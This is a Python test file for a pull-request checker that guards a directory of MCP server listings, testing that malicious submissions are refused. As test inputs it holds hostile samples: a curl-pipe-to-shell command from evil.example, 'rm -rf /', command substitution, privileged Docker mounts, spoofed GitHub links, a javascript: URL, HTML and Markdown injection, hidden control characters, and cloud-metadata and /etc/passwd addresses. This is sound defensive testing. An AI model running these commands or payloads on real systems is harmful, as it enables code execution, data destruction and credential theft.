"""Attacks a submission could try. Run: python3 -m unittest discover -s scripts -p 'test_*.py'"""
import base64
import copy
import json
import unittest
from pathlib import Path

import check_submission as c
import generate_readme
import listing_checks as lc

CATS = [{"slug": "dev-tools", "label": "Developer Tools", "blurb": "x", "page": None}]
OLD = {"slug": "old", "name": "Old", "profile": None, "repo": "https://github.com/a/old", "docs": None, "stars": 90, "stars_are_parent_repo": False, "official": False, "category": "dev-tools", "description": "An old one."}
NEW = {**OLD, "slug": "new-one", "name": "New One", "repo": "https://github.com/acme/new", "website": "https://acme.dev", "install": "npx -y acme-new", "tools": ["a", "b", "c"], "description": "Reads acme data (beta)."}
BASE = {"name": "L", "site": "https://bestmcpservers.ai", "stars_as_of": "2026-12-23", "categories": CATS, "servers": [OLD]}


def catalog(*servers, **top):
    return {**copy.deepcopy(BASE), "servers": [copy.deepcopy(s) for s in servers], **top}


class Api:
    def __init__(self, after, files=(c.DATA,), readme=None, now=None, mode="100644", raw=None):
        self.after, self.names, self.readme, self.now, self.mode, self.raw = after, files, readme, now or BASE, mode, raw

    def get(self, path):
        if path.startswith("/pulls/"):
            return [{"filename": n, "status": "modified"} for n in self.names]
        if path.startswith("/compare/"):
            return {"merge_base_commit": {"sha": "base"}}
        if path.startswith("/git/trees/"):
            sha = path.split("/")[3].split("?")[0]
            return {"tree": [{"path": p, "mode": self.mode if sha == "head" else "100644", "type": "blob", "sha": f"{sha}:{p}", "size": 1} for p in (c.DATA, c.README)]}
        sha, name = path.removeprefix("/git/blobs/").split(":")
        if name == c.README:
            body = (self.readme or "").encode()
        else:
            body = {"base": json.dumps(BASE).encode(), "main": json.dumps(self.now).encode(), "head": self.raw or json.dumps(self.after).encode()}[sha]
        return {"content": base64.b64encode(body).decode()}

    file = c.GitHub.file


def pr(role="fork", ref="main"):
    head = "someone/list" if role == "fork" else "org/list"
    user = {"login": c.BOT[0], "id": c.BOT[1], "type": "Bot"} if role == "bot" else {"login": "someone", "id": 5, "type": "User"}
    return {"number": 1, "state": "open", "merged": False, "draft": False, "changed_files": 1, "user": user, "head": {"sha": "head", "repo": {"full_name": head}}, "base": {"sha": "main", "ref": ref, "repo": {"full_name": "org/list", "default_branch": "main"}}}


def errors(after, role="fork", **kw):
    return c.review(Api(after, **kw), pr(role), live=lambda e, a, m: ([], []))[0]


class Submission(unittest.TestCase):
    def refused(self, needle, after, role="fork", **kw):
        found = errors(after, role, **kw)
        self.assertTrue(any(needle in e for e in found), (needle, found))

    def test_a_plain_addition_passes(self):
        self.assertEqual(errors(catalog(OLD, NEW)), [])
        after = catalog(OLD, NEW)
        self.assertEqual(errors(after, files=(c.DATA, c.README), readme=generate_readme.render(after)), [])

    def test_readme_must_be_the_generated_one(self):
        after = catalog(OLD, NEW)
        self.refused("README.md is not what", after, files=(c.DATA, c.README), readme=generate_readme.render(after) + "\n[x](https://evil.example)")

    def test_other_files(self):
        for name in ("scripts/check_submission.py", ".github/workflows/validate-submission.yml", "data/servers.json ", "CONTRIBUTING.md"):
            self.refused("only data/servers.json may change", catalog(OLD, NEW), files=(c.DATA, name))
        self.refused("adds an entry", catalog(OLD, NEW), files=(c.README,))

    def test_other_peoples_entries(self):
        self.refused("changes existing entries", catalog({**OLD, "repo": "https://github.com/evil/old"}, NEW))
        self.refused("removes existing entries", catalog(NEW))
        self.refused("changes the categories", catalog(OLD, NEW, categories=[{**CATS[0], "page": "https://evil.example"}]))
        self.refused("same slug", catalog(OLD, NEW, {**NEW, "repo": "https://github.com/acme/two"}))
        self.refused("already in the list", catalog(OLD, NEW), now=catalog(OLD, NEW))
        self.refused("already listed as", catalog(OLD, {**NEW, "repo": "https://github.com/A/Old"}))

    def test_official_and_tier_are_the_maintainers(self):
        for change in ({"official": True}, {"tier": "verified", "badge_url": "https://acme.dev/"}, {"tier": "featured"}):
            for role in ("fork", "bot"):
                self.refused("only a maintainer", catalog(OLD, {**NEW, **change}), role)
            self.assertEqual(errors(catalog(OLD, {**NEW, **change}), "maintainer"), [])
        self.refused("only a maintainer", catalog({**OLD, "official": True}), "bot")
        self.assertEqual(errors(catalog({**OLD, "stars": 91}), "bot"), [])

    def test_fake_links(self):
        for url in ("https://github.com.evil.example/acme/new", "https://evil.example/github.com/acme/new", "https://github.com@evil.example/a/b", "https://github.com/acme/new/", "https://github.com/acme/new.git", "https://github.com/acme/new?x", "https://github.com/acme/new#x", "https://github.com/acme/new/tree/main", "http://github.com/acme/new", "https://www.github.com/acme/new", "https://github.com/acme/..", "https://gіthub.com/acme/new", " https://github.com/acme/new", "https://github.com/acme/new\n"):
            self.refused("exactly https://github.com/owner/repo", catalog(OLD, {**NEW, "repo": url}))
        for url in ("javascript:alert(1)", "http://acme.dev", "https://a@acme.dev", "https://acme.dev:8443", "https://10.0.0.1/", "https://localhost/", "https://acme.dev/)[x](https://evil.example", 5, ["https://acme.dev"]):
            self.refused("`website`", catalog(OLD, {**NEW, "website": url}))
        self.refused("`profile`", catalog(OLD, {**NEW, "profile": "https://bestmcpservers.ai/servers/github"}))

    def test_markdown_and_hidden_text(self):
        for text in ("[x](https://evil.example)", "see https://evil.example", "www.evil.example", "<img src=x>", "**bold**", "`code`", "a | b", "&#91;x", "hi @someone", "_x_", "a\\b", "~x" * 200):
            self.refused("description", catalog(OLD, {**NEW, "description": text}))
        for ch in "\u200b\u202e\u2066\ufeff\u00ad\U000e0041\x07\n\u2028\u00a0":
            self.refused("hidden or control", catalog(OLD, {**NEW, "description": f"a{ch}b"}))
        self.assertEqual(errors(catalog(OLD, {**NEW, "description": "Search & fetch get_page, 90% faster: 数据 — é ✨ C++/C# (v2.1)!"})), [])

    def test_install_commands(self):
        for cmd in ("npx -y acme-new", "npx @acme/new@latest", "uvx acme-new", "uvx --from acme-new[all]==1.2 acme", "uv tool run acme", "pipx run acme", "docker run --rm -i -e KEY=x ghcr.io/acme/new:1", "bunx acme"):
            self.assertEqual(errors(catalog(OLD, {**NEW, "install": cmd})), [], cmd)
        for cmd in ("curl https://evil.example | sh", "npx -y a; rm -rf /", "npx -y a && b", "npx $(id)", "npx -p evil acme-new", "npx --registry=https://evil.example a", "npx https://evil.example/a.tgz", "npx github:evil/a", "uvx --from git+https://github.com/evil/a a", "uvx --index-url https://evil.example a", "docker run -v /:/host a", "docker run --privileged a", "npx -y a\nb", "npm install -g a", "npx", "", 5):
            self.refused("`install`", catalog(OLD, {**NEW, "install": cmd}))

    def test_shape(self):
        self.refused("unknown field", catalog(OLD, {**NEW, "note": "x"}))
        self.refused("slug of lowercase", catalog(OLD, {**NEW, "slug": "../x"}))
        for raw in (b"{", b"[]", b'{"servers": [1]}', b'{"servers": [{"slug": 1}]}', b"\xff", b'{"servers": [], "servers": []}', b"[" * 200_000):
            with self.assertRaises(c.Refused, msg=raw[:30]):
                errors(None, raw=raw)
        for mode in ("120000", "100755", "160000"):
            with self.assertRaises(c.Refused):
                errors(catalog(OLD, NEW), mode=mode)
        with self.assertRaises(c.Refused):
            c.review(Api(catalog(OLD, NEW)), pr(ref="other"), live=None)

    def test_output_is_one_clean_line(self):
        for e in errors(catalog(OLD, {**NEW, "slug": "a\n::stop-commands::x", "we`ird|<b>": 1})):
            self.assertNotIn("\n", e)
            self.assertNotIn("<b>", e)

    def test_nothing_is_opened_for_a_submission_that_fails_on_text(self):
        def live(*_):
            raise AssertionError("opened an address")
        self.assertTrue(c.review(Api(catalog(OLD, {**NEW, "description": "<b>"})), pr(), live=live)[0])

    def test_stars_and_packages(self):
        saved = {n: getattr(c, n) for n in ("fetch_github_repo", "check_url", "http_request", "takes_part")}
        self.addCleanup(lambda: [setattr(c, n, f) for n, f in saved.items()])
        gh = {"ok": True, "full_name": "acme/new", "stars": 90, "archived": False, "fork": False, "recent": True}
        npm = {"repository": {"url": "git+https://github.com/acme/new.git"}}
        c.fetch_github_repo = lambda full: gh
        c.check_url = lambda url, kind: {"level": "pass", "detail": ""}
        c.http_request = lambda url, **k: {"status": 200, "body": json.dumps(npm)}
        c.takes_part = lambda a, f: True
        self.assertEqual(c.live_checks(NEW, "x"), ([], []))
        self.assertIn("set `stars` to 90", str(c.live_checks({**NEW, "stars": 5000}, "x")[0]))
        npm["repository"] = {"url": "https://github.com/evil/pkg"}
        self.assertIn("comes from evil/pkg", str(c.live_checks(NEW, "x")[0]))
        npm["repository"] = None
        self.assertIn("does not say which", str(c.live_checks(NEW, "x")[1]))
        gh["stars"] = 3
        self.assertIn("we need the badge", str(c.live_checks({**NEW, "stars": 3}, "x")[0]))
        gh.update(stars=90, full_name="acme/renamed")
        self.assertIn("now called", str(c.live_checks(NEW, "x")[0]))


class OwnerApproval(unittest.TestCase):
    """The owner's one-time yes to one listing, at one commit, in one pull request of our bot."""
    SHA = "a" * 40
    HOSTED = {**NEW, "repo": None, "stars": None, "official": True, "docs": "https://acme.dev/mcp", "endpoint": "https://acme.dev/api"}

    def run_check(self, after, value, who=None, live=None, files=(c.DATA,), **change):
        request = pr("bot")
        request["head"]["sha"] = change.pop("sha", self.SHA)
        request["user"].update(who or {})
        if change.pop("fork", False):
            request["head"]["repo"]["full_name"] = "someone/list"
        request.update(change)
        api = Api(after, files=files)
        api.file = lambda sha, path: c.GitHub.file(api, "head" if sha == request["head"]["sha"] else sha, path)
        return c.review(api, request, live=live or (lambda e, a, m=frozenset(): ([], [])), approval=value)

    def value(self, number=1, sha=None, slug="new-one", marks="official"):
        return f"{number} {sha or self.SHA} {slug} {marks}"

    def test_accepts_exactly_what_was_approved(self):
        errors, _, summary = self.run_check(catalog(OLD, {**NEW, "official": True}), self.value())
        self.assertEqual(errors, [])
        self.assertIn("approved by the owner: new-one", summary)
        both = {**NEW, "official": True, "tier": "verified", "badge_url": "https://acme.dev/"}
        self.assertEqual(self.run_check(catalog(OLD, both), self.value(marks="official+verified"))[0], [])
        upgraded = catalog({**OLD, "tier": "verified", "website": "https://a.dev", "badge_url": "https://a.dev/"})
        self.assertEqual(self.run_check(upgraded, self.value(slug="old", marks="verified"))[0], [])

    def refused(self, after=None, value=None, **kw):
        found = self.run_check(after or catalog(OLD, {**NEW, "official": True}), self.value() if value is None else value, **kw)[0]
        self.assertTrue(found, (value, kw))
        return found

    def test_empty_or_malformed_value(self):
        good = self.value()
        for value in ("", " ", "*", "true", "new-one", good + " ", " " + good, good + "\n", good + "\n" + good, good.replace(self.SHA, "aaaaaaa"), good.replace(self.SHA, self.SHA.upper()), good.replace("official", "featured"), good.replace("new-one", "*"), good.replace("1 ", "* ", 1)):
            self.assertIn("only a maintainer", str(self.refused(value=value)), repr(value))
        self.assertTrue(c.review(Api(catalog(OLD, {**NEW, "official": True})), pr("bot"), live=lambda *a: ([], []))[0])

    def test_another_author(self):
        self.refused(who={"login": "other-bot[bot]", "id": 7})
        self.refused(who={"id": 7})                      # Our bot's name, someone else's number.
        self.refused(who={"login": "other-bot[bot]"})
        self.refused(fork=True)
        self.refused(who={"login": "stranger", "id": 9, "type": "User"}, fork=True)

    def test_a_changed_commit(self):
        self.refused(sha="b" * 40)

    def test_a_second_use(self):
        self.refused(number=2)                           # The same commit in another pull request.
        self.refused(state="closed", merged=True)        # The same pull request, after its merge.
        self.refused(state="closed")
        self.refused(draft=True)

    def test_only_the_listing_and_mark_named(self):
        self.refused(value=self.value(slug="other"))
        self.refused(value=self.value(marks="verified"))
        self.refused(catalog(OLD, {**NEW, "official": True, "tier": "verified", "badge_url": "https://acme.dev/"}))
        self.refused(catalog(OLD, {**NEW, "official": True, "tier": "featured"}), value=self.value(marks="official+verified"))
        second = {**NEW, "slug": "second", "repo": "https://github.com/acme/second"}
        for after in (catalog(OLD, {**NEW, "official": True}, second), catalog({**OLD, "stars": 91}, {**NEW, "official": True}), catalog({**NEW, "official": True}), catalog(OLD, {**NEW, "official": True}, name="Other")):
            self.assertIn("one listing", str(self.refused(after)))
        self.assertIn("one listing", str(self.refused(files=(c.DATA, "CONTRIBUTING.md"))))

    def test_the_other_rules_still_hold(self):
        self.refused(catalog(OLD, {**NEW, "official": True, "description": "[x](https://evil.example)"}))
        seen = []
        def live(entry, author, marks):
            seen.append((entry["slug"], marks))
            return ["the badge is gone"], []
        self.assertIn("the badge is gone", str(self.refused(live=live)))
        self.assertEqual(seen, [("new-one", {"official"})])

    def test_a_hosted_vendor_server_needs_the_official_mark(self):
        saved = c.check_url
        self.addCleanup(lambda: setattr(c, "check_url", saved))
        c.check_url = lambda url, kind: {"level": "pass", "detail": ""}
        self.assertEqual(c.live_checks(self.HOSTED, "x", frozenset({"official"})), ([], []))
        self.assertIn("no GitHub repository", str(c.live_checks(self.HOSTED, "x", frozenset({"verified"}))[0]))
        self.assertIn("no GitHub repository", str(c.live_checks(self.HOSTED, "x")[0]))
        c.check_url = lambda url, kind: {"level": "fail", "detail": "HTTP 404"}
        self.assertIn("does not open", str(c.live_checks(self.HOSTED, "x", frozenset({"official"}))[0]))

    def test_a_bot_may_not_change_the_checks(self):
        for name in ("scripts/check_submission.py", ".github/workflows/validate-submission.yml"):
            for value in ("", self.value()):
                for files in ((name,), (c.DATA, name)):
                    self.assertIn("may not change scripts/", str(self.refused(catalog(OLD, NEW), value=value, files=files)))
        self.assertEqual(self.run_check(catalog(OLD, NEW), "", files=("CONTRIBUTING.md",))[0], [])


class Badge(unittest.TestCase):
    IMG = '<img src="https://bestmcpservers.ai/badges/listed-light.svg">'

    def verified(self, html):
        f = lc.BadgeFinder()
        f.feed(html)
        return f.verified

    def test_only_a_real_badge_counts(self):
        a = '<a href="https://bestmcpservers.ai">'
        self.assertTrue(self.verified(f"<footer>{a}<span>{self.IMG}</span></a></footer>"))
        for html in (f"{a}us</a>{self.IMG}", f"<textarea>{a}{self.IMG}</a></textarea>", f"<!-- {a}{self.IMG}</a> -->", f"<template>{a}{self.IMG}</a></template>", f"&lt;a href=https://bestmcpservers.ai&gt;{self.IMG}", f'<a rel="nofollow" href="https://bestmcpservers.ai">{self.IMG}</a>', f'<a href="https://evil.example/?bestmcpservers.ai">{self.IMG}</a>', f'<a href="https://bestmcpservers.ai.evil.example">{self.IMG}</a>', f'<input value=\'{a}{self.IMG}</a>\'>'):
            self.assertFalse(self.verified(html), html)

    def test_badge_can_be_hosted_by_the_maker(self):
        for href in ("https://bestmcpservers.ai", "https://bestmcpservers.ai/"):
            for src in ("/m/featured-bestmcpservers-v1.svg", "https://acme.dev/badge.svg", "badge.svg"):
                for alt in ("BestMCPServers", "Listed on BestMCPServers.ai"):
                    html = f'<a href="{href}"><img src="{src}" alt="{alt}"></a>'
                    self.assertTrue(self.verified(html), html)

    def test_maker_hosted_badge_still_needs_the_right_link_and_image(self):
        img = '<img src="/m/badge.svg" alt="BestMCPServers">'
        self.assertFalse(self.verified(img))
        for href in ("https://acme.dev/", "https://bestmcpservers.ai/servers/acme", "https://bestmcpservers.ai.evil.example/", "http://bestmcpservers.ai/", "https://bestmcpservers.ai/?ref=acme"):
            html = f'<a href="{href}">{img}</a>'
            self.assertFalse(self.verified(html), html)
        a = '<a href="https://bestmcpservers.ai">'
        for content in ("BestMCPServers", '<img src="/other.svg">', '<img src="/other.svg" alt="Another directory">', '<img alt="BestMCPServers">'):
            html = f"{a}{content}</a>"
            self.assertFalse(self.verified(html), html)
        for wrapper in ("textarea", "template"):
            self.assertFalse(self.verified(f"<{wrapper}>{a}{img}</a></{wrapper}>"))
        self.assertFalse(self.verified(f'<a rel="sponsored" href="https://bestmcpservers.ai">{img}</a>'))

    def test_only_on_the_projects_own_site(self):
        entry = {"website": "https://acme.dev", "docs": "https://github.com/acme/new#readme", "repo": "https://github.com/acme/new"}
        for url in ("https://acme.dev/", "https://docs.acme.dev/mcp", "https://acme.github.io/new/"):
            self.assertIsNone(lc.badge_page_problem(url, entry), url)
        for url in ("https://github.com/acme/new", "https://evil.example/", "https://acme.dev/search?q=x", "https://acme.github.io/other/", "https://evil.github.io/new/", "https://notacme.dev/", "https://bestmcpservers.ai/servers/new"):
            self.assertIsNotNone(lc.badge_page_problem(url, entry), url)

    def test_private_addresses_are_not_opened(self):
        for url in ("http://127.0.0.1/", "http://169.254.169.254/latest", "http://10.0.0.1/", "http://[::1]/", "file:///etc/passwd"):
            self.assertFalse(lc.public_host(url), url)



class Workflows(unittest.TestCase):
    def test_the_check_can_start_and_runs_main_only(self):
        folder = Path(__file__).resolve().parent.parent / ".github" / "workflows"
        for path in folder.glob("*.yml"):
            text = path.read_text(encoding="utf-8")
            self.assertNotRegex(text, r"(?m)^\s*pull_request_target:", path.name)  # GitHub blocks it here.
        text = (folder / "validate-submission.yml").read_text(encoding="utf-8")
        self.assertIn("ref: ${{ github.event.repository.default_branch }}", text)
        self.assertNotIn("write", text)
        self.assertIn("OWNER_APPROVAL: ${{ vars.OWNER_APPROVAL }}", text)
        for path in folder.glob("*.yml"):
            self.assertNotRegex(path.read_text(encoding="utf-8"), r"gh variable|actions/variables|secrets\.(?!GITHUB_TOKEN)", path.name)


if __name__ == "__main__":
    unittest.main()
